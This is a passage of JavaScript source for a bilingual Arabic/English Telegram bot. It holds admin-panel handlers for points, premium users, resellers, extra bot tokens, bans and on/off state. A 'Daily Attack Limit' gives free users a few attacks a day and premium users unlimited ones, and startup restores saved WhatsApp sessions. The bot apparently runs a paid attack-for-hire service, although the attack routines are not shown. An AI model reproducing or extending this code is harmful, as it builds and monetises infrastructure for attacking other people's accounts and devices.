                lang === 'en' ? `<blockquote>Send the user ID to add points to:</blockquote>` : `<blockquote>أرسل ID المستخدم لإضافة نقاط:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('points_remove', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'points_remove_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the user ID to remove points from:</blockquote>` : `<blockquote>أرسل ID المستخدم لخصم نقاط منه:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('points_set', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'points_set_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the user ID to set points for:</blockquote>` : `<blockquote>أرسل ID المستخدم لضبط نقاطه:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('points_view', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'points_view_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the user ID to view their points:</blockquote>` : `<blockquote>أرسل ID المستخدم لعرض نقاطه:</blockquote>`,
{ reply_markup: kb }
);
        });

        
        NOR.callbackQuery('admin_premium', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createSubAdminKeyboard('premium', lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.wizard} <b>Manage Premium Users</b>\n\n➕ Add — Send user ID\n➖ Remove — Send user ID\n📋 List — View all premium</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>⭐ <b>إدارة المميزين</b>\n\n➕ إضافة — أرسل ID المستخدم\n➖ إزالة — أرسل ID المستخدم\n📋 القائمة — عرض كل المميزين</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('add_premium', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_add_premium');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to add as premium:</blockquote>` : `<blockquote>أرسل ID المستخدم لإضافته مميز:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('remove_premium', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_remove_premium');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to remove from premium:</blockquote>` : `<blockquote>أرسل ID المستخدم لإزالته من المميزين:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('list_premium', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const premium = db.premium || [];
            const msg = premium.length > 0
                ? `<blockquote>📋 <b>${lang === 'en' ? 'Premium Users' : 'المميزين'}</b>\n\n${premium.map((id, i) => `${i + 1}. <code>${id}</code>`).join('\n')}</blockquote>`
                : `<blockquote>📋 ${lang === 'en' ? 'No premium users.' : 'لا يوجد مميزين.'}</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_resellers', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createSubAdminKeyboard('reseller', lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.trophy} <b>Manage Resellers</b>\n\n➕ Add — Send user ID\n➖ Remove — Send user ID\n📋 List — View all resellers</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>🔄 <b>إدارة التجار</b>\n\n➕ إضافة — أرسل ID المستخدم\n➖ إزالة — أرسل ID المستخدم\n📋 القائمة — عرض كل التجار</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('add_reseller', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_add_reseller');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to add as reseller:</blockquote>` : `<blockquote>أرسل ID المستخدم لإضافته تاجر:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('remove_reseller', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_remove_reseller');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to remove from resellers:</blockquote>` : `<blockquote>أرسل ID المستخدم لإزالته من التجار:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('list_reseller', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const resellers = db.resellers || [];
            const msg = resellers.length > 0
                ? `<blockquote>📋 <b>${lang === 'en' ? 'Resellers' : 'التجار'}</b>\n\n${resellers.map((id, i) => `${i + 1}. <code>${id}</code>`).join('\n')}</blockquote>`
                : `<blockquote>📋 ${lang === 'en' ? 'No resellers.' : 'لا يوجد تجار.'}</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_tokens', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createSubAdminKeyboard('token', lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ticket} <b>Manage Bot Tokens</b>\n\n➕ Add — Send bot token\n➖ Remove — Send bot token\n📋 List — View all tokens</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>🔑 <b>إدارة التوكنز</b>\n\n➕ إضافة — أرسل توكن البوت\n➖ إزالة — أرسل التوكن\n📋 القائمة — عرض كل التوكنز</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('add_token', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_add_token');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the bot token to add:</blockquote>` : `<blockquote>أرسل توكن البوت لإضافته:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('remove_token', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_remove_token');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the bot token to remove:</blockquote>` : `<blockquote>أرسل التوكن لإزالته:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('list_token', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const tokens = db.tokens || [];
            const msg = tokens.length > 0
                ? `<blockquote>📋 <b>${lang === 'en' ? 'Bot Tokens' : 'توكنز البوتات'}</b>\n\n${tokens.map((t, i) => `${i + 1}. <code>${t.token.substring(0, 15)}...</code>`).join('\n')}</blockquote>`
                : `<blockquote>📋 ${lang === 'en' ? 'No extra tokens.' : 'لا توجد توكنز إضافية.'}</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_banned', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'Ban' : 'حظر', callback_data: 'ban_user', style: 'danger', icon_custom_emoji_id: '5870972873450984431' },
                    { text: lang === 'en' ? 'Unban' : 'إلغاء حظر', callback_data: 'unban_user', style: 'success', icon_custom_emoji_id: '5429405838345265327' }
                ],
                [
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
            const msg = lang === 'en'
                ? `<blockquote>${CE.lock} <b>Manage Banned Users</b>\n\n🚫 Ban — Send user ID to ban\n✅ Unban — Send user ID to unban</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>🚫 <b>إدارة المحظورين</b>\n\n🚫 حظر — أرسل ID المستخدم\n✅ إلغاء حظر — أرسل ID المستخدم</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('ban_user', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_ban_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to ban:</blockquote>` : `<blockquote>أرسل ID المستخدم لحظره:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('unban_user', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_unban_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send user ID to unban:</blockquote>` : `<blockquote>أرسل ID المستخدم لإلغاء الحظر:</blockquote>`,
{ reply_markup: kb }
);
        });

        
        NOR.callbackQuery('admin_welcome', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            setState(userId, 'admin_set_welcome');
            const kb = createCancelKeyboard(lang);
            const current = db.welcomeMsg || (lang === 'en' ? '(not set)' : '(غير محدد)');
            const msg = lang === 'en'
                ? `<blockquote>${CE.memo} <b>Set Welcome Message</b>\n\nCurrent: ${current}\n\nSend the new welcome message. It will be shown when the bot is OFF.</blockquote>`
                : `<blockquote>📨 <b>رسالة الترحيب</b>\n\nالحالية: ${current}\n\nأرسل رسالة الترحيب الجديدة. ستظهر عندما يكون البوت متوقف.</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery('admin_botstate', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const current = db.botState || 'on';
            const keyboard = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'ON' : 'تشغيل', callback_data: 'botstate_on', style: 'success', icon_custom_emoji_id: '4956436416142771580' },
                    { text: lang === 'en' ? 'OFF' : 'إيقاف', callback_data: 'botstate_off', style: 'danger', icon_custom_emoji_id: '6039505337151655702' }
                ],
                [
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
            const msg = lang === 'en'
                ? `<blockquote>${CE.settings} <b>Bot State</b>\n\nCurrent: <b>${current === 'on' ? '🟢 ON' : '🔴 OFF'}</b>\n\nWhen OFF, only admins can use the bot.</blockquote>`
                : `<blockquote>🔌 <b>حالة البوت</b>\n\nالحالية: <b>${current === 'on' ? '🟢 يعمل' : '🔴 متوقف'}</b>\n\nعند الإيقاف، فقط الأدمنية يمكنهم استخدام البوت.</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('botstate_on', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            if (!isAdmin(userId)) return;
            let db = getDB();
            db.botState = 'on';
            saveDB(db);
            const lang = db.lang[userId] || 'ar';
            const keyboard = createBackKeyboard('admin_panel', lang);
            await editOrReply(ctx, `<blockquote>🟢 ${lang === 'en' ? 'Bot is now ON.' : 'البوت يعمل الآن.'}</blockquote>`, { reply_markup: keyboard });
        });

        NOR.callbackQuery('botstate_off', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            if (!isAdmin(userId)) return;
            let db = getDB();
            db.botState = 'off';
            saveDB(db);
            const lang = db.lang[userId] || 'ar';
            const keyboard = createBackKeyboard('admin_panel', lang);
            await editOrReply(ctx, `<blockquote>🔴 ${lang === 'en' ? 'Bot is now OFF. Only admins can use it.' : 'البوت متوقف الآن. فقط الأدمنية يمكنهم استخدامه.'}</blockquote>`, { reply_markup: keyboard });
        });

        

        // ===== Daily Attack Limit Management =====
        NOR.callbackQuery('admin_daily_limit', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'Set Limit' : 'تحديد العدد', callback_data: 'set_daily_limit', style: 'success', icon_custom_emoji_id: '5197269100878907942' }
                ],
                [
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
            const currentLimit = db.dailyAttackLimit !== undefined ? db.dailyAttackLimit : 3;
            const msg = lang === 'en'
                ? `<blockquote>${CE.chart} <b>Daily Attack Limit</b>

Current limit: <b>${currentLimit}</b> free attacks per day.

⭐ Premium users have unlimited attacks.

Click "Set Limit" to change it.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.chart} <b>حد الهجمات اليومي</b>\n\nالحد الحالي: <b>${currentLimit}</b> هجمة مجانية يومياً.\n\n⭐ المميزون لديهم هجمات بلا حدود.\n\nاضغط "تحديد العدد" لتغييره.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('set_daily_limit', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            setState(userId, 'admin_set_daily_limit');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>📊 <b>Set Daily Attack Limit</b>

Send the new daily limit number.
Example: <code>5</code>

Set to <code>0</code> to disable free attacks.</blockquote>`
                : `<blockquote>📊 <b>تحديد حد الهجمات اليومي</b>
\nأرسل العدد الجديد للحد اليومي.\nمثال: <code>5</code>\n\nاضبط <code>0</code> لإيقاف الهجمات المجانية.</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        // ===== Invite Reward Management =====
        NOR.callbackQuery('admin_invite_reward', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'Set Reward' : 'تحديد المكافأة', callback_data: 'set_invite_reward', style: 'success', icon_custom_emoji_id: '5197269100878907942' }
                ],
                [
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
            const currentReward = db.inviteReward !== undefined ? db.inviteReward : 10;
            const msg = lang === 'en'
                ? `<blockquote>${CE.link} <b>Invite Reward</b>

Current reward: <b>${currentReward}</b> points per new user.

When a user invites someone, they get this many points.

Click "Set Reward" to change it.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.link} <b>مكافأة الدعوة</b>\n\nالمكافأة الحالية: <b>${currentReward}</b> نقطة لكل مستخدم جديد.\n\nعندما يدعو المستخدم شخصاً، يحصل على هذا العدد من النقاط.\n\nاضغط "تحديد المكافأة" لتغييرها.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('set_invite_reward', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            setState(userId, 'admin_set_invite_reward');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>🎁 <b>Set Invite Reward</b>

Send the new invite reward points.
Example: <code>20</code></blockquote>`
                : `<blockquote>🎁 <b>تحديد مكافأة الدعوة</b>\n\nأرسل النقاط الجديدة للمكافأة.\nمثال: <code>20</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.catch(async (err) => {
            log('error', 'BOT', err.message);
            if (err instanceof GrammyError) log('error', 'Grammy', err.description);
            else if (err instanceof HttpError) log('error', 'HTTP', err.message);
        });

        
        NOR.start().then(() => {
            activeBots[token] = NOR;
            log('success', null, `Bot Started with Grammy! (${config.bot})`);
            if (token === config.mainToken) {
                log('info', 'SYSTEM', 'Checking for saved WhatsApp sessions...');
                AutoLovingWithNOR(NOR);
            }
        }).catch(async (err) => {
            log('error', 'STARTUP', `Failed to connect token: ${token.substring(0, 10)}... Error: ${err.message}`);
            console.error('Bot start error details:', err);
            if (err.message && (err.message.includes('404') || err.message.includes('401') || err.message.includes('Unauthorized'))) {
                await NORNaverdead(token, err.message);
            }
        });

        return NOR;

    } catch (err) {
        log('error', 'STARTUP', `Could not start bot with token: ${token.substring(0, 10)}... Error: ${err.message}`);
        console.error(err);
    }
}

console.log(`
╔═══════════════════════════════════════════╗
║     𝘋𝘳. 𝘢𝘩𝘮𝘦𝘥 BOT SYSTEM v4.0                  ║
║     👨‍💻 ${DEVELOPER.full}                    ║
║     Full Button-Based + Admin Panel      ║
╚═══════════════════════════════════════════╝
`);

startNORLoveBot(config.mainToken);

const db = getDB();
if (db.tokens && db.tokens.length > 0) {
    db.tokens.forEach(obj => startNORLoveBot(obj.token));
} else {
    log('info', null, 'No extra bots found in database.');
}
